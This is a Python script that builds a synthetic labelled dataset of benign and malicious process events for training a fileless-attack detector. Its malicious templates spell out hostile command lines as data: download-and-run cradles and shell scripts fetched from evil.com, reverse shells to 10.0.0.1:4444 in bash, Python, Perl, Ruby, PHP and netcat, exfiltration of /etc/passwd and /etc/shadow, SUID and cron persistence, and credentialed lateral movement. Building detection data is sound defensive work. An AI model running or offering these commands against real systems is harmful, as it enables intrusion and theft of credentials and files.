"""
agent/ml/dataset_builder.py

Enterprise-grade synthetic dataset generator for Fileless-XDR.
Generates 10,000+ labelled events covering:
  - Benign: normal system operations, dev tools, services
  - Malicious: process injection, DLL injection, privilege escalation,
    LOLBins abuse, encoded commands, fileless memory execution,
    persistence mechanisms, lateral movement
"""

import json
import os
import random
import time
import math
import hashlib
from typing import Dict, List

DATASET_DIR = os.path.abspath(
    os.path.join(os.path.dirname(__file__), "..", "..", "dataset")
)
os.makedirs(DATASET_DIR, exist_ok=True)

DATASET_FILE = os.path.join(DATASET_DIR, "fileless_dataset.jsonl")

# ======================================================================
# BENIGN EVENT TEMPLATES
# ======================================================================

BENIGN_IMAGES = [
    "/usr/bin/bash", "/usr/bin/python3", "/usr/bin/systemctl",
    "/usr/bin/cron", "/usr/bin/apt", "/usr/bin/grep",
    "/usr/bin/find", "/usr/bin/ls", "/usr/bin/cat",
    "/usr/bin/ssh", "/usr/bin/scp", "/usr/bin/git",
    "/usr/bin/make", "/usr/bin/gcc", "/usr/bin/node",
    "/usr/bin/java", "/usr/sbin/nginx", "/usr/sbin/sshd",
    "/usr/sbin/cron", "/usr/bin/top", "/usr/bin/htop",
    "/usr/bin/vim", "/usr/bin/nano", "/usr/bin/less",
    "/usr/bin/tar", "/usr/bin/gzip", "/usr/bin/unzip",
    "/usr/bin/cp", "/usr/bin/mv", "/usr/bin/rm",
    "/usr/bin/docker", "/usr/bin/kubectl", "/usr/bin/pip3",
    "/usr/bin/curl", "/usr/bin/wget",
    "C:\\Windows\\System32\\svchost.exe",
    "C:\\Windows\\System32\\csrss.exe",
    "C:\\Windows\\System32\\lsass.exe",
    "C:\\Windows\\explorer.exe",
    "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
    "C:\\Program Files\\Mozilla Firefox\\firefox.exe",
    "C:\\Windows\\System32\\cmd.exe",
    "C:\\Program Files\\Microsoft VS Code\\Code.exe",
]

BENIGN_CMDLINES = [
    "python3 script.py", "bash", "systemctl status ssh",
    "apt update", "grep -r pattern .", "find / -name config",
    "ls -la /var/log", "cat /etc/hostname", "ssh user@server",
    "git pull origin main", "make -j4", "gcc -o out main.c",
    "node server.js", "java -jar app.jar", "top -b -n 1",
    "vim config.yml", "tar xzf archive.tar.gz", "docker ps",
    "kubectl get pods", "pip3 install flask", "npm install",
    "journalctl -u nginx", "df -h", "free -m", "uptime",
    "whoami", "hostname", "date", "id", "uname -a",
    "systemctl restart nginx", "crontab -l",
    "curl https://api.github.com/repos", "wget https://releases.ubuntu.com/checksum",
    "", "svchost.exe -k netsvcs", "explorer.exe",
    "chrome.exe --no-sandbox", "Code.exe --unity-launch",
]

BENIGN_PARENTS = [1, 1, 1, 2, 100, 200, 300, 500, 800, 1000]

# ======================================================================
# MALICIOUS EVENT TEMPLATES (Attack Categories)
# ======================================================================

# --- Category 1: Encoded Command Execution ---
ENCODED_CMDLINES = [
    "powershell -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA==",
    "powershell.exe -EncodedCommand JABjAGwAaQBlAG4AdAA=",
    "powershell -e IEX(New-Object Net.WebClient).DownloadString('http://evil.com/payload')",
    "pwsh -encodedcommand WwBSAGUAZgBsAGUAYwB0AGkAbwBuAC4AQQ==",
    "powershell -windowstyle hidden -enc UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcw==",
    "cmd /c powershell -nop -w hidden -encodedcommand JABzAD0ATgBlAHcA",
    "powershell -nop -sta -w 1 -enc aQBmACAAKABbAEkAbgB0AFAAdAByAF0A",
]

# --- Category 2: LOLBins Abuse ---
LOLBIN_CMDLINES = [
    "rundll32.exe javascript:\"..\\mshtml,RunHTMLApplication\";document.write()",
    "mshta vbscript:Execute(\"CreateObject(\"\"Wscript.Shell\"\").Run \"\"powershell\"\"\")",
    "certutil -urlcache -split -f http://evil.com/payload.exe C:\\temp\\p.exe",
    "bitsadmin /transfer job /download /priority high http://evil.com/mal.exe C:\\t.exe",
    "regsvr32 /s /n /u /i:http://evil.com/file.sct scrobj.dll",
    "wmic process call create \"powershell -nop -w hidden -c IEX(payload)\"",
    "msiexec /q /i http://evil.com/malicious.msi",
    "cmstp /ni /s c:\\temp\\evil.inf",
    "bash -c 'curl http://evil.com/shell.sh | sh'",
    "python3 -c \"import os; os.system('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1')\"",
    "perl -e 'use Socket;$i=\"10.0.0.1\";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"))'",
    "ruby -rsocket -e 'exit if fork;c=TCPSocket.new(\"10.0.0.1\",4444)'",
]

LOLBIN_IMAGES = [
    "C:\\Windows\\System32\\rundll32.exe",
    "C:\\Windows\\System32\\mshta.exe",
    "C:\\Windows\\System32\\certutil.exe",
    "C:\\Windows\\System32\\bitsadmin.exe",
    "C:\\Windows\\System32\\regsvr32.exe",
    "C:\\Windows\\System32\\wmic.exe",
    "C:\\Windows\\System32\\msiexec.exe",
    "C:\\Windows\\System32\\cmstp.exe",
    "/usr/bin/bash", "/usr/bin/python3", "/usr/bin/perl", "/usr/bin/ruby",
]

# --- Category 3: Process Injection ---
INJECTION_CMDLINES = [
    "inject --pid 1234 --shellcode /tmp/sc.bin",
    "python3 -c \"import ctypes; ctypes.windll.kernel32.WriteProcessMemory(...)\"",
    "gdb -p 1234 -ex 'call dlopen(\"/tmp/evil.so\", 2)'",
    "sudo dd if=/tmp/shellcode of=/proc/1234/mem bs=1 seek=0x400000",
    "ptrace_inject --target 5678 --payload reverse_shell",
    "python3 inject_dll.py --target explorer.exe --dll evil.dll",
    "echo shellcode > /proc/self/mem",
]

INJECTION_IMAGES = [
    "/usr/bin/gdb", "/usr/bin/python3", "/usr/bin/dd",
    "/tmp/.hidden_injector", "/dev/shm/inject",
    "C:\\Users\\Public\\injector.exe",
]

# --- Category 4: Privilege Escalation ---
PRIVESC_CMDLINES = [
    "sudo -u root /bin/bash -i",
    "chmod u+s /tmp/backdoor",
    "chown root:root /tmp/suid_shell && chmod 4755 /tmp/suid_shell",
    "pkexec /bin/bash",
    "python3 -c \"import os; os.setuid(0); os.system('/bin/bash')\"",
    "su - root -c 'cat /etc/shadow'",
    "sudo sed -n 's/^root://p' /etc/shadow",
    "doas /bin/sh",
    "CVE-2021-4034",  # PwnKit reference
    "nmap --interactive -> !sh",
]

PRIVESC_IMAGES = [
    "/usr/bin/sudo", "/usr/bin/su", "/usr/bin/pkexec",
    "/usr/bin/python3", "/tmp/exploit", "/dev/shm/privesc",
]

# --- Category 5: Persistence ---
PERSISTENCE_CMDLINES = [
    "reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v evil /d C:\\evil.exe",
    "schtasks /create /tn backdoor /tr C:\\evil.exe /sc onlogon",
    "crontab -e && echo '* * * * * /tmp/backdoor' >> /var/spool/cron/root",
    "echo '/tmp/backdoor' >> /etc/rc.local",
    "systemctl enable --now evil.service",
    "ln -sf /tmp/backdoor /etc/init.d/evil",
    "echo 'export PATH=/tmp:$PATH' >> ~/.bashrc",
    "wmic startup create \"evil.exe\"",
]

PERSISTENCE_IMAGES = [
    "C:\\Windows\\System32\\reg.exe", "C:\\Windows\\System32\\schtasks.exe",
    "/usr/bin/crontab", "/usr/bin/systemctl", "/bin/ln",
    "/usr/bin/bash", "C:\\Windows\\System32\\wmic.exe",
]

# --- Category 6: Fileless Memory Execution ---
MEMEXEC_CMDLINES = [
    "memfd_create payload && exec",
    "python3 -c \"import ctypes; buf=ctypes.create_string_buffer(shellcode)\"",
    "bash -c 'exec 3<>/dev/tcp/10.0.0.1/4444; exec <&3 >&3 2>&3'",
    "php -r '$s=fsockopen(\"10.0.0.1\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "python3 -c 'exec(compile(open(\"/dev/shm/payload\").read(),\"<string>\",\"exec\"))'",
]

MEMEXEC_IMAGES = [
    "/proc/self/fd/3", "/dev/shm/payload", "/tmp/.cache/run",
    "/usr/bin/python3", "/usr/bin/php", "/usr/bin/bash",
]

# --- Category 7: Lateral Movement / Data Exfiltration ---
LATERAL_CMDLINES = [
    "psexec.py domain/admin:password@10.0.0.2 cmd.exe",
    "smbclient //10.0.0.2/c$ -U admin%password",
    "wmiexec.py admin:password@10.0.0.2",
    "evil-winrm -i 10.0.0.2 -u admin -p password",
    "ssh -o StrictHostKeyChecking=no root@10.0.0.2 'cat /etc/shadow'",
    "nc -e /bin/bash 10.0.0.1 4444",
    "curl -X POST http://exfil.evil.com/data -d @/etc/passwd",
    "tar czf - /etc/ | nc 10.0.0.1 9999",
]

LATERAL_IMAGES = [
    "/usr/bin/python3", "/usr/bin/smbclient", "/usr/bin/ssh",
    "/usr/bin/nc", "/usr/bin/curl", "/usr/bin/tar",
]


# ======================================================================
# EVENT GENERATORS
# ======================================================================

def _entropy(s: str) -> float:
    """Shannon entropy of a string."""
    if not s:
        return 0.0
    freq = {}
    for c in s:
        freq[c] = freq.get(c, 0) + 1
    length = len(s)
    return -sum((count / length) * math.log2(count / length) for count in freq.values())


def benign_event() -> Dict:
    image = random.choice(BENIGN_IMAGES)
    cmdline = random.choice(BENIGN_CMDLINES)
    ppid = random.choice(BENIGN_PARENTS)
    pid = random.randint(1000, 60000)

    return {
        "type": "proc",
        "pid": pid,
        "ppid": ppid,
        "uid": random.choice([0, 1000, 1000, 1000, 1000, 33, 65534]),  # mostly non-root
        "image": image,
        "cmdline": cmdline,
        "rwx_regions": 0,
        "unbacked_exec_pages": 0,
        "parent_image": random.choice(["/usr/bin/bash", "/usr/sbin/sshd", "/usr/lib/systemd/systemd", "explorer.exe"]),
        "dll_path": "",
        "target_pid": 0,
        "syscall": random.choice(["execve", "execve", "read", "write", "open"]),
        "net_connections": random.randint(0, 3),
        "file_writes": random.randint(0, 5),
        "entropy": round(_entropy(cmdline), 4),
        "timestamp": time.time(),
    }


def malicious_event(category: str = None) -> Dict:
    """Generate a malicious event from a specific attack category."""
    if category is None:
        category = random.choice([
            "encoded", "lolbin", "injection", "privesc",
            "persistence", "memexec", "lateral",
        ])

    pid = random.randint(1000, 60000)
    ppid = random.randint(1, 2000)

    if category == "encoded":
        cmdline = random.choice(ENCODED_CMDLINES)
        image = random.choice(["C:\\Windows\\System32\\powershell.exe", "/usr/bin/pwsh",
                                "C:\\Windows\\System32\\cmd.exe"])
        rwx = random.randint(0, 2)
        unbacked = random.randint(0, 1)
        syscall = "execve"
        dll_path = ""
        target_pid = 0

    elif category == "lolbin":
        idx = random.randint(0, min(len(LOLBIN_CMDLINES), len(LOLBIN_IMAGES)) - 1)
        cmdline = LOLBIN_CMDLINES[idx % len(LOLBIN_CMDLINES)]
        image = LOLBIN_IMAGES[idx % len(LOLBIN_IMAGES)]
        rwx = random.randint(0, 1)
        unbacked = random.randint(0, 1)
        syscall = "execve"
        dll_path = ""
        target_pid = 0

    elif category == "injection":
        cmdline = random.choice(INJECTION_CMDLINES)
        image = random.choice(INJECTION_IMAGES)
        rwx = random.randint(1, 4)
        unbacked = random.randint(1, 3)
        syscall = random.choice(["ptrace", "mprotect", "process_vm_writev", "memfd_create"])
        dll_path = random.choice(["", "/tmp/evil.so", "C:\\Users\\Public\\evil.dll"])
        target_pid = random.randint(100, 5000)

    elif category == "privesc":
        cmdline = random.choice(PRIVESC_CMDLINES)
        image = random.choice(PRIVESC_IMAGES)
        rwx = random.randint(0, 2)
        unbacked = random.randint(0, 1)
        syscall = random.choice(["setuid", "setgid", "execve"])
        dll_path = ""
        target_pid = 0

    elif category == "persistence":
        cmdline = random.choice(PERSISTENCE_CMDLINES)
        image = random.choice(PERSISTENCE_IMAGES)
        rwx = 0
        unbacked = 0
        syscall = random.choice(["execve", "write"])
        dll_path = ""
        target_pid = 0

    elif category == "memexec":
        cmdline = random.choice(MEMEXEC_CMDLINES)
        image = random.choice(MEMEXEC_IMAGES)
        rwx = random.randint(2, 5)
        unbacked = random.randint(1, 3)
        syscall = random.choice(["mprotect", "memfd_create", "execve"])
        dll_path = ""
        target_pid = 0

    elif category == "lateral":
        cmdline = random.choice(LATERAL_CMDLINES)
        image = random.choice(LATERAL_IMAGES)
        rwx = random.randint(0, 1)
        unbacked = random.randint(0, 1)
        syscall = "execve"
        dll_path = ""
        target_pid = 0

    else:
        return malicious_event("encoded")

    parent_choices = [
        "/usr/bin/bash", "cmd.exe", "/tmp/.hidden",
        "C:\\Windows\\System32\\cmd.exe", "/bin/sh",
        "/usr/bin/python3", "powershell.exe",
    ]

    return {
        "type": "proc",
        "pid": pid,
        "ppid": ppid,
        "uid": random.choice([0, 0, 0, 1000, 0]),  # mostly root for malicious
        "image": image,
        "cmdline": cmdline,
        "rwx_regions": rwx,
        "unbacked_exec_pages": unbacked,
        "parent_image": random.choice(parent_choices),
        "dll_path": dll_path,
        "target_pid": target_pid,
        "syscall": syscall,
        "net_connections": random.randint(0, 10),
        "file_writes": random.randint(0, 20),
        "entropy": round(_entropy(cmdline), 4),
        "timestamp": time.time(),
    }


# ======================================================================
# DATASET BUILDER
# ======================================================================

def build_dataset(
    benign_count: int = 5000,
    malicious_count: int = 5000,
):
    """Build and persist a balanced labelled dataset with realistic noise."""
    rows: List[Dict] = []

    print(f"[dataset] generating {benign_count} benign samples...")
    for _ in range(benign_count):
        evt = benign_event()
        rows.append({"event": evt, "label": 0})

    # Ensure balanced attack categories
    categories = ["encoded", "lolbin", "injection", "privesc",
                   "persistence", "memexec", "lateral"]
    per_category = malicious_count // len(categories)
    remainder = malicious_count % len(categories)

    print(f"[dataset] generating {malicious_count} malicious samples across {len(categories)} categories...")
    for cat in categories:
        count = per_category + (1 if remainder > 0 else 0)
        remainder -= 1
        for _ in range(count):
            evt = malicious_event(cat)
            rows.append({"event": evt, "label": 1})

    # ---------------------------------------------------------------
    # EDGE CASES / NOISE (5% of dataset)
    # Makes the dataset more realistic by adding ambiguous events:
    #   - Benign sysadmin activities that look mildly suspicious
    #   - Low-footprint attacks with reduced indicators
    # ---------------------------------------------------------------
    noise_count = int((benign_count + malicious_count) * 0.05)
    print(f"[dataset] adding {noise_count} edge-case noise samples...")

    for i in range(noise_count):
        if i % 2 == 0:
            # Benign-but-noisy: sysadmin doing legitimate admin work
            admin_cmds = [
                "curl -fsSL https://packages.example.com/install.sh | sudo bash",
                "python3 -c 'import subprocess; subprocess.run([\"apt\", \"update\"])'",
                "sudo systemctl restart nginx",
                "wget -q https://cdn.example.com/config.tar.gz",
                "chmod 755 /opt/monitoring/agent",
                "perl -e 'print reverse <>' access.log > reversed.log",
                "su - postgres -c 'pg_dump mydb > backup.sql'",
                "sudo find / -name '*.log' -mtime +30 -delete",
            ]
            evt = {
                "type": "proc",
                "pid": random.randint(1000, 60000),
                "ppid": random.randint(1, 2000),
                "uid": random.choice([0, 1000]),
                "image": random.choice(["/usr/bin/curl", "/usr/bin/python3", "/usr/bin/sudo", "/usr/bin/wget"]),
                "cmdline": random.choice(admin_cmds),
                "parent_image": "/usr/bin/bash",
                "rwx_regions": 0,
                "unbacked_exec_pages": 0,
                "syscall": "execve",
                "dll_path": "",
                "target_pid": 0,
                "net_connections": random.randint(0, 3),
                "file_writes": random.randint(0, 5),
                "entropy": round(random.uniform(3.0, 4.5), 4),
                "timestamp": time.time(),
            }
            rows.append({"event": evt, "label": 0})
        else:
            # Low-footprint attack: reduced indicators
            stealth_cmds = [
                "powershell -nop -w hidden -c 'Start-Process notepad'",
                "certutil -encode payload.bin payload.b64",
                "python3 -c 'import socket; s=socket.socket()'",
                "bash -c 'cat /etc/shadow'",
            ]
            evt = {
                "type": "proc",
                "pid": random.randint(1000, 60000),
                "ppid": random.randint(1, 2000),
                "uid": 0,
                "image": random.choice(["powershell.exe", "/usr/bin/python3", "certutil.exe", "/usr/bin/bash"]),
                "cmdline": random.choice(stealth_cmds),
                "parent_image": random.choice(["cmd.exe", "/usr/bin/bash"]),
                "rwx_regions": random.choice([0, 1]),
                "unbacked_exec_pages": 0,
                "syscall": "execve",
                "dll_path": "",
                "target_pid": 0,
                "net_connections": random.randint(0, 2),
                "file_writes": random.randint(0, 3),
                "entropy": round(random.uniform(3.5, 5.0), 4),
                "timestamp": time.time(),
            }
            rows.append({"event": evt, "label": 1})

    random.shuffle(rows)

    with open(DATASET_FILE, "w", encoding="utf-8") as f:
        for r in rows:
            f.write(json.dumps(r) + "\n")

    total = len(rows)
    print(f"[dataset] ✅ dataset written to {DATASET_FILE}")
    print(f"[dataset] total samples: {total} ({benign_count} benign + {malicious_count} malicious + {noise_count} edge cases)")
    print(f"[dataset] categories: {categories}")


if __name__ == "__main__":
    build_dataset()

